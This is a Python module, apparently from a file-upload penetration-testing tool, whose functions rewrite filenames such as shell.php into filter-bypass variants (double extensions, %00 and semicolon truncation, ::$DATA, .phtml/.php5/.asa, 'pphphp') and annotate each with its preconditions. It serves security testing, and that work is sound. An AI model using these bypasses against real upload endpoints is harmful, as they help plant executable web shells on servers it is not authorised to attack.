"""A · Extension and filename variants (pure payload -> payload functions)."""

from __future__ import annotations

from dataclasses import replace

from ..core.model import UploadPayload, UploadTransform
from ..core.utils import basename, replace_extension, split_extension
from .base import ALL_PARSERS, make_transform

CATEGORY = "extension"


def _suffix(suffix: str):
    def apply(payload: UploadPayload) -> UploadPayload:
        return replace(payload, filename=payload.filename + suffix)

    return apply


def _set_extension(extension: str, *, parser_scope: list[str] | None = None):
    def apply(payload: UploadPayload) -> UploadPayload:
        changed = replace_extension(payload.filename, extension)
        # A filename without a suffix gets the candidate suffix appended.
        if changed == payload.filename and "." not in basename(payload.filename):
            changed = payload.filename + "." + extension
        return replace(payload, filename=changed)

    return apply


def ext_case_mix(payload: UploadPayload) -> UploadPayload:
    _stem, ext = split_extension(payload.filename)
    if not ext:
        return replace(payload, filename=payload.filename + ".PHP")
    return replace(payload, filename=replace_extension(payload.filename, ext.upper()))


def ext_double_append_image(payload: UploadPayload) -> UploadPayload:
    return replace(payload, filename=payload.filename + ".jpg")


def ext_double_php_last(payload: UploadPayload) -> UploadPayload:
    stem, ext = split_extension(payload.filename)
    if not ext:
        return replace(payload, filename=f"{payload.filename}.jpg.php")
    if ext.lower() == "php":
        new_ext = f"jpg.{ext}"
    else:
        new_ext = f"{ext}.php"
    directory, slash, _base = payload.filename.rpartition("/")
    return replace(payload, filename=f"{directory}{slash}{stem}.{new_ext}")


def ext_double_write_php(payload: UploadPayload) -> UploadPayload:
    return replace(payload, filename=replace_extension(payload.filename, "pphphp"))


def ext_multi_dot(payload: UploadPayload) -> UploadPayload:
    _stem, ext = split_extension(payload.filename)
    if not ext:
        return replace(payload, filename=payload.filename + "..php")
    return replace(payload, filename=replace_extension(payload.filename, f".{ext}"))


def ext_unicode_dot(payload: UploadPayload) -> UploadPayload:
    return replace(payload, filename=payload.filename + "．")


def ext_long_prefix(payload: UploadPayload) -> UploadPayload:
    return replace(payload, filename=("A" * 240) + payload.filename)


def name_shorten(payload: UploadPayload) -> UploadPayload:
    directory, slash, base = payload.filename.replace("\\", "/").rpartition("/")
    _stem, ext = split_extension(base)
    short = f"s.{ext}" if ext else "s"
    return replace(payload, filename=f"{directory}{slash}{short}")


TRANSFORMS: list[UploadTransform] = [
    make_transform(
        id="ext_case_mix",
        name="大小写混合（.PHP）",
        category=CATEGORY,
        description="把末尾扩展名改为大写；针对只按小写 .php 比较的扩展名黑名单。",
        applicable_when=["ext_blacklist_php", "waf_regex_php", "filename_regex_block"],
        parser_scope=ALL_PARSERS,
        fn=ext_case_mix,
        example="shell.php → shell.PHP",
        risk_note="大小写敏感过滤只出现在部分实现；不保证后端仍按 PHP 解析。",
    ),
    make_transform(
        id="ext_double_append_image",
        name="双扩展名（末尾追加 .jpg）",
        category=CATEGORY,
        description="在现有文件名后追加图片后缀，构造 shell.php.jpg / shell.PHP.jpg 形式的骨架。",
        applicable_when=["ext_blacklist_php", "ext_whitelist_image", "filename_regex_block"],
        parser_scope=ALL_PARSERS,
        fn=ext_double_append_image,
        example="shell.php → shell.php.jpg",
        risk_note="是否解析取决于 Apache/Nginx/IIS 对多扩展名的处理；不能据此假定成功。",
    ),
    make_transform(
        id="ext_double_php_last",
        name="双扩展名（PHP 在末位）",
        category=CATEGORY,
        description="构造 shell.jpg.php：图片名在前、PHP 扩展名在最后，用于观察解析器取首个还是末个扩展名。",
        applicable_when=["ext_blacklist_php", "ext_whitelist_image", "filename_sanitized"],
        parser_scope=["apache", "nginx", "php", "php_fpm", "generic"],
        fn=ext_double_php_last,
        example="shell.php → shell.jpg.php",
        risk_note="解析差异依赖具体服务器配置；Apache 的 AddHandler 可能取首个扩展名。",
    ),
    make_transform(
        id="ext_semicolon",
        name="分号截断（;.jpg）",
        category=CATEGORY,
        description="在文件名后追加 ';.jpg'，利用 IIS/旧版 PHP 的分号截断差异。",
        applicable_when=["iis_only", "ext_blacklist_php", "ext_whitelist_image"],
        parser_scope=["iis", "php", "generic"],
        fn=_suffix(";.jpg"),
        example="shell.php → shell.php;.jpg",
        risk_note="仅旧版 IIS/特定 PHP 配置存在分号截断；现代版本通常拒绝。",
    ),
    make_transform(
        id="ext_trailing_space",
        name="尾部空格",
        category=CATEGORY,
        description="末尾追加普通空格；Windows 文件系统可能忽略文件名尾随空格。",
        applicable_when=["filename_sanitized", "ext_blacklist_php"],
        parser_scope=ALL_PARSERS,
        fn=_suffix(" "),
        example="shell.php → 'shell.php '",
        risk_note="尾随空格是否被去除取决于文件系统与上传组件，且可能影响回显路径。",
    ),
    make_transform(
        id="ext_trailing_dot",
        name="尾部点号",
        category=CATEGORY,
        description="末尾追加点号；Windows 通常忽略最后的点，黑名单却可能已检查通过。",
        applicable_when=["filename_sanitized", "ext_blacklist_php", "iis_only"],
        parser_scope=["iis", "php", "apache", "generic"],
        fn=_suffix("."),
        example="shell.php → shell.php.",
        risk_note="依赖 Windows/IIS 文件名规范化；Linux 目标通常无此效果。",
    ),
    make_transform(
        id="ext_ntfs_ads",
        name="NTFS 数据流（::$DATA）",
        category=CATEGORY,
        description="追加 ::$DATA，利用 Windows NTFS 备用数据流语法；评估解析器是否按 shell.php 处理。",
        applicable_when=["ext_blacklist_php", "iis_only", "filename_sanitized"],
        parser_scope=["iis", "generic"],
        fn=_suffix("::$DATA"),
        example="shell.php → shell.php::$DATA",
        risk_note="仅 Windows NTFS 场景有意义；现代 IIS 与上传组件通常已处理。",
    ),
    make_transform(
        id="ext_null_byte",
        name="空字节截断（%00）",
        category=CATEGORY,
        description="追加 %00.jpg，用 C 字符串截断的历史差异作知识示意。",
        applicable_when=["ext_blacklist_php", "waf_regex_php"],
        parser_scope=["php", "apache", "generic"],
        fn=_suffix("%00.jpg"),
        example="shell.php → shell.php%00.jpg",
        risk_note="PHP 5.3.4 之后已修复此类空字节截断；仅作历史差异参考。",
    ),
    make_transform(
        id="ext_dot_space",
        name="点后接空格（ .jpg）",
        category=CATEGORY,
        description="追加 ' .jpg'，用于比较解析器对空白、扩展名分隔符的容错。",
        applicable_when=["filename_regex_block", "ext_whitelist_image"],
        parser_scope=ALL_PARSERS,
        fn=_suffix(" .jpg"),
        example="shell.php → shell.php .jpg",
        risk_note="行为高度依赖解析器；不得假定存在通用绕过。",
    ),
    make_transform(
        id="ext_alt_php5",
        name="PHP 替代扩展名（.php5）",
        category=CATEGORY,
        description="改为 .php5；旧版 Apache/PHP 可能将 php5 映射到 PHP 处理器。",
        applicable_when=["ext_blacklist_php", "waf_regex_php", "filename_regex_block"],
        parser_scope=ALL_PARSERS,
        fn=_set_extension("php5"),
        example="shell.php → shell.php5",
        risk_note="取决于 Apache AddType/AddHandler 与 PHP 配置；现代发行版通常不默认启用。",
    ),
    make_transform(
        id="ext_alt_php4",
        name="PHP 替代扩展名（.php4）",
        category=CATEGORY,
        description="改为 .php4；仅用于探测旧版处理器映射。",
        applicable_when=["ext_blacklist_php", "filename_regex_block"],
        parser_scope=ALL_PARSERS,
        fn=_set_extension("php4"),
        example="shell.php → shell.php4",
        risk_note="极旧环境才可能解析；现代环境通常按静态文件处理。",
    ),
    make_transform(
        id="ext_alt_php3",
        name="PHP 替代扩展名（.php3）",
        category=CATEGORY,
        description="改为 .php3；作为历史扩展名映射的探测骨架。",
        applicable_when=["ext_blacklist_php", "filename_regex_block"],
        parser_scope=ALL_PARSERS,
        fn=_set_extension("php3"),
        example="shell.php → shell.php3",
        risk_note="仅历史配置可能生效，不代表现代目标可绕过。",
    ),
    make_transform(
        id="ext_alt_phtml",
        name="PHP 替代扩展名（.phtml）",
        category=CATEGORY,
        description="改为 .phtml；常见于仍保留 PHP 处理器映射的 Apache 环境。",
        applicable_when=["ext_blacklist_php", "waf_regex_php", "filename_regex_block"],
        parser_scope=ALL_PARSERS,
        fn=_set_extension("phtml"),
        example="shell.php → shell.phtml",
        risk_note="黑名单若覆盖 .phtml 则无效；解析依赖 AddType/AddHandler。",
    ),
    make_transform(
        id="ext_alt_pht",
        name="PHP 替代扩展名（.pht）",
        category=CATEGORY,
        description="改为 .pht；探测较冷门但可能仍映射到 PHP 的扩展名。",
        applicable_when=["ext_blacklist_php", "waf_regex_php", "length_limit"],
        parser_scope=ALL_PARSERS,
        fn=_set_extension("pht"),
        example="shell.php → shell.pht",
        risk_note="仅部分旧配置支持；不能假定所有 PHP 环境识别。",
    ),
    make_transform(
        id="ext_alt_phar",
        name="PHP 替代扩展名（.phar）",
        category=CATEGORY,
        description="改为 .phar；评估 phar 是否被 Web 服务器当作可由 PHP 解析的脚本。",
        applicable_when=["ext_blacklist_php", "filename_regex_block"],
        parser_scope=ALL_PARSERS,
        fn=_set_extension("phar"),
        example="shell.php → shell.phar",
        risk_note=".phar 常被当作归档文件或直接下载，默认不一定执行。",
    ),
    make_transform(
        id="ext_alt_jspx",
        name="JSP 替代扩展名（.jspx）",
        category=CATEGORY,
        description="改为 .jspx；用于探测 Tomcat/JSP 解析差异（同组还包括 .jspf/.jsw/.jsv）。",
        applicable_when=["waf_regex_php", "filename_regex_block", "ext_whitelist_image"],
        parser_scope=["apache", "nginx", "generic"],
        fn=_set_extension("jspx"),
        example="shell.jsp → shell.jspx",
        risk_note="仅适用于部署了 JSP/Tomcat 映射的环境；本工具不判定目标技术栈。",
    ),
    make_transform(
        id="ext_alt_asp_asa",
        name="ASP/ASPX 替代扩展名（.asa）",
        category=CATEGORY,
        description="改为 .asa；IIS 旧配置中同组还包括 .cer/.cdx/.asax/.ashx/.asmx。",
        applicable_when=["iis_only", "filename_regex_block", "ext_whitelist_image"],
        parser_scope=["iis", "generic"],
        fn=_set_extension("asa"),
        example="shell.asp → shell.asa",
        risk_note="仅部分 IIS 处理器映射识别 .asa，不能脱离目标配置使用。",
    ),
    make_transform(
        id="ext_alt_perl_cgi",
        name="Perl 替代扩展名（.cgi）",
        category=CATEGORY,
        description="改为 .cgi；用于 Perl 场景的处理器映射探测。",
        applicable_when=["filename_regex_block", "ext_whitelist_image"],
        parser_scope=["apache", "nginx", "generic"],
        fn=_set_extension("cgi"),
        example="shell.pl → shell.cgi",
        risk_note="需要目标显式配置 CGI/Perl 处理；现代环境默认关闭。",
    ),
    make_transform(
        id="ext_alt_python_py",
        name="Python 替代扩展名（.py）",
        category=CATEGORY,
        description="改为 .py；仅配合特定 WSGI/框架映射时才有解析意义。",
        applicable_when=["filename_regex_block", "ext_whitelist_image"],
        parser_scope=["apache", "nginx", "generic"],
        fn=_set_extension("py"),
        example="shell.py → shell.py",
        risk_note="常规 Web 服务器不会直接执行上传目录中的 .py 文件。",
    ),
    make_transform(
        id="ext_case_alt_combo",
        name="大小写 + 替代扩展名（.PHp5）",
        category=CATEGORY,
        description="将扩展名改为大小写混合的 .PHp5，测试字符串比较与处理器映射是否一致。",
        applicable_when=["ext_blacklist_php", "waf_regex_php", "filename_regex_block"],
        parser_scope=ALL_PARSERS,
        fn=_set_extension("PHp5"),
        example="shell.php → shell.PHp5",
        risk_note="两处比较逻辑不一致时才可能生效；仅作探测骨架。",
    ),
    make_transform(
        id="ext_double_write_php",
        name="双写扩展名（.pphphp）",
        category=CATEGORY,
        description="将扩展名双写为 .pphphp；朴素地删除一次 'php' 后可能变成 .php。",
        applicable_when=["waf_regex_php", "filename_regex_block"],
        parser_scope=ALL_PARSERS,
        fn=ext_double_write_php,
        example="shell.php → shell.pphphp",
        risk_note="只影响非递归的字符串替换过滤器；现代 WAF 通常不会如此实现。",
    ),
    make_transform(
        id="ext_multi_dot",
        name="多点前缀（shell..php）",
        category=CATEGORY,
        description="在基名与扩展名之间插入额外点号，比较解析器对连续点号的处理。",
        applicable_when=["filename_regex_block", "filename_sanitized"],
        parser_scope=ALL_PARSERS,
        fn=ext_multi_dot,
        example="shell.php → shell..php",
        risk_note="多数文件系统与解析器会归并点号；仅作差异探测。",
    ),
    make_transform(
        id="ext_trailing_semicolon",
        name="末尾分号（.php;）",
        category=CATEGORY,
        description="在文件名末尾追加分号，与分号截断作为一组对比观察。",
        applicable_when=["iis_only", "ext_blacklist_php"],
        parser_scope=["iis", "php", "generic"],
        fn=_suffix(";"),
        example="shell.php → shell.php;",
        risk_note="只有会把分号后内容当作参数的旧解析器才可能出现差异。",
    ),
    make_transform(
        id="ext_url_encoded_space",
        name="URL 编码空格（%20）",
        category=CATEGORY,
        description="追加 %20，观察传输层解码与文件系统规范化的先后顺序。",
        applicable_when=["waf_regex_php", "filename_regex_block", "filename_sanitized"],
        parser_scope=ALL_PARSERS,
        fn=_suffix("%20"),
        example="shell.php → shell.php%20",
        risk_note="仅当某一层把 %20 当空格而另一层保留字面量时才可能出现差异。",
    ),
    make_transform(
        id="ext_unicode_dot",
        name="Unicode 全角点（．）",
        category=CATEGORY,
        description="追加全角点字符 U+FF0E，用于观察 Unicode 归一化发生在过滤前还是过滤后。",
        applicable_when=["waf_regex_php", "filename_regex_block", "filename_sanitized"],
        parser_scope=ALL_PARSERS,
        fn=ext_unicode_dot,
        example="shell.php → shell.php．",
        risk_note="多数解析器不会把全角点当成扩展名分隔符；仅作归一化差异提示。",
    ),
    make_transform(
        id="ext_htaccess_disguise",
        name=".htaccess 尾部伪装（;.htaccess）",
        category=CATEGORY,
        description="追加 ;.htaccess，比较白名单/黑名单对分号与隐藏文件名的处理。",
        applicable_when=["apache_only", "htaccess_allowed", "filename_sanitized"],
        parser_scope=["apache", "php", "generic"],
        fn=_suffix(";.htaccess"),
        example="shell.php → shell.php;.htaccess",
        risk_note=".htaccess 生效依赖 AllowOverride 与上传目录权限；不能假定可写入。",
    ),
    make_transform(
        id="ext_long_prefix",
        name="超长文件名前缀",
        category=CATEGORY,
        description="前置 240 个 A，观察 255 字节文件名截断后扩展名是否仍保留。",
        applicable_when=["length_limit", "filename_regex_block", "filename_sanitized"],
        parser_scope=ALL_PARSERS,
        fn=ext_long_prefix,
        example="shell.php → AAAA…shell.php",
        risk_note="需要特定文件系统/上传组件截断行为；超长名也可能直接报错。",
    ),
    make_transform(
        id="name_shorten",
        name="短文件名（压缩基名为 s）",
        category=CATEGORY,
        description="将基名压缩为 s，保留扩展名；用于长度受限路径下的骨架对比。",
        applicable_when=["length_limit", "filename_regex_block"],
        parser_scope=ALL_PARSERS,
        fn=name_shorten,
        example="shell.php → s.php",
        risk_note="仅缩短名称，不改变解析语义；长度仍受上传组件配置约束。",
    ),
]
